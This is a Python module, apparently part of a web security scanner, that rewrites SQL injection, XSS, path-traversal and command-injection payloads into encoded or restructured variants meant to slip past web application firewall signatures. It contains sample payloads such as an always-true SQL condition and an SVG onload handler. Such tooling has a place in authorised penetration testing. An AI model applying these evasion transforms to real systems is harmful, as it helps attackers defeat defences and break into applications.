"""WAF-evasion payload mutators (tamper transforms).

These rewrite a payload into equivalent forms that the TARGET still parses and
executes, but whose byte pattern no longer matches common WAF signatures —
the same idea as sqlmap tamper scripts. Encryption is NOT used here on purpose:
an encrypted payload is inert because the server cannot interpret it.

    from payloads.mutators import mutate, expand
    mutate("' OR 1=1--", "sqli")        # -> list of bypass variants
    expand(PAYLOADS, "xss")             # mutate a whole payload list
"""
from __future__ import annotations

from urllib.parse import quote

# ---- generic transforms ---------------------------------------------------

def url_encode(p: str) -> str:
    return quote(p, safe="")

def double_url_encode(p: str) -> str:
    return quote(quote(p, safe=""), safe="")

def case_swap(p: str) -> str:
    # Flip case of letters — defeats case-sensitive keyword signatures.
    return p.swapcase()

def mixed_case(p: str) -> str:
    out = []
    for i, ch in enumerate(p):
        out.append(ch.upper() if i % 2 == 0 else ch.lower())
    return "".join(out)

def space_to_comment(p: str) -> str:
    return p.replace(" ", "/**/")

def space_to_tab(p: str) -> str:
    return p.replace(" ", "\t")

def space_to_newline(p: str) -> str:
    return p.replace(" ", "%0a")

# ---- SQL-specific ---------------------------------------------------------

_SQL_KEYWORDS = ["SELECT", "UNION", "WHERE", "FROM", "AND", "OR", "ORDER",
                 "GROUP", "INSERT", "UPDATE", "DELETE", "SLEEP", "BENCHMARK"]

def sql_inline_comment_keywords(p: str) -> str:
    out = p
    for kw in _SQL_KEYWORDS:
        for variant in (kw, kw.lower()):
            if variant in out and len(variant) >= 3:
                spliced = variant[: len(variant) // 2] + "/**/" + variant[len(variant) // 2:]
                out = out.replace(variant, spliced)
    return out

def sql_versioned_comment(p: str) -> str:
    # MySQL executes /*!... */ content; WAFs often ignore it.
    out = p
    for kw in _SQL_KEYWORDS:
        if kw in out.upper():
            # wrap the first matching keyword (case-insensitive) once
            idx = out.upper().find(kw)
            out = out[:idx] + "/*!50000" + out[idx:idx + len(kw)] + "*/" + out[idx + len(kw):]
            break
    return out

def sql_equiv_true(p: str) -> str:
    # Equivalent always-true conditions that dodge "OR 1=1" signatures.
    return (p.replace("1=1", "2>1").replace("'1'='1", "'2'>'1'")
             .replace("1 = 1", "2 > 1"))

# ---- XSS-specific ---------------------------------------------------------

def html_entity_encode(p: str) -> str:
    # Decimal HTML entities for the structural chars.
    special = {"<": "&#60;", ">": "&#62;", '"': "&#34;", "'": "&#39;",
               "(": "&#40;", ")": "&#41;"}
    return "".join(special.get(c, c) for c in p)

def js_fromcharcode(p: str) -> str:
    # Rebuild the payload via String.fromCharCode(...) (kept intact by the DOM).
    codes = ",".join(str(ord(c)) for c in p)
    return f"eval(String.fromCharCode({codes}))"

def xss_tag_variation(p: str) -> str:
    # Swap the classic <script>alert(1)</script> shape for an event handler.
    low = p.lower()
    if "<script>" in low or "alert(" in low:
        return "<svg/onload=confirm(1)>"
    return p

# ---- path-traversal / LFI -------------------------------------------------

def lfi_overlong(p: str) -> str:
    return p.replace("../", "..%c0%af").replace("..\\", "..%c1%9c")

def lfi_double_encode(p: str) -> str:
    return p.replace("../", "..%252f").replace("/", "%252f")

def append_nullbyte(p: str) -> str:
    return p + "%00"


GENERIC = [url_encode, double_url_encode, case_swap, mixed_case]

BY_CATEGORY = {
    "sqli": [sql_inline_comment_keywords, sql_versioned_comment, sql_equiv_true,
             space_to_comment, space_to_newline],
    "blind_sqli": [sql_inline_comment_keywords, sql_versioned_comment,
                   sql_equiv_true, space_to_comment],
    "nosqli": [space_to_comment],
    "xss": [mixed_case, html_entity_encode, xss_tag_variation, js_fromcharcode],
    "dom_xss": [mixed_case, xss_tag_variation, js_fromcharcode],
    "cmdi": [space_to_tab, space_to_newline],
    "ssti": [space_to_comment],
    "lfi": [lfi_overlong, lfi_double_encode, append_nullbyte],
    "xpath": [mixed_case],
    "ldap": [url_encode],
    "crlf": [double_url_encode],
    "open_redirect": [url_encode, double_url_encode],
    "ssrf": [url_encode, double_url_encode],
}


def mutate(payload: str, category: str | None = None, max_variants: int = 12) -> list:
    """Return WAF-bypass variants of a payload (original first, de-duplicated)."""
    if payload is None:
        return []
    payload = str(payload)
    variants = [payload]
    funcs = list(GENERIC) + BY_CATEGORY.get((category or "").lower(), [])
    for f in funcs:
        try:
            v = f(payload)
        except Exception:
            continue
        if v and v not in variants:
            variants.append(v)
    return variants[:max_variants]


def expand(payloads, category: str | None = None, max_per: int = 6) -> list:
    """Mutate a whole payload list into a de-duplicated expanded list."""
    out, seen = [], set()
    for p in payloads or []:
        for v in mutate(p, category, max_per):
            if v not in seen:
                seen.add(v)
                out.append(v)
    return out


def expand_for_scope(payloads, category, scope) -> list:
    """Return expanded payloads only when evasion is enabled on the scope."""
    if getattr(scope, "evasion", False):
        return expand(payloads, category)
    return list(payloads or [])
